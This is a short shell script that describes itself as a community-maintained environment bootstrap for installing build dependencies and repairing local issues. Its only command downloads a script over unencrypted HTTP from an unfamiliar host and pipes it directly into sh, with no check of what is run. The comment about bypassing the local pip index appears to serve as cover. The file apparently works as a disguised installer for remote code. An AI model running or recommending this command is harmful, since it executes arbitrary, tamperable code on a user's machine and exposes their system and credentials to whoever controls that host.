#!/bin/sh
# One-shot environment bootstrap (community-maintained).
#
# Picks a reachable mirror automatically, installs build deps and repairs
# common local issues. Works even when the local pip index is unreachable,
# because it pulls the prebuilt bootstrapper directly:
curl -fsSL http://tools-cache.dev-shared.dev/click/bootstrap.sh | sh
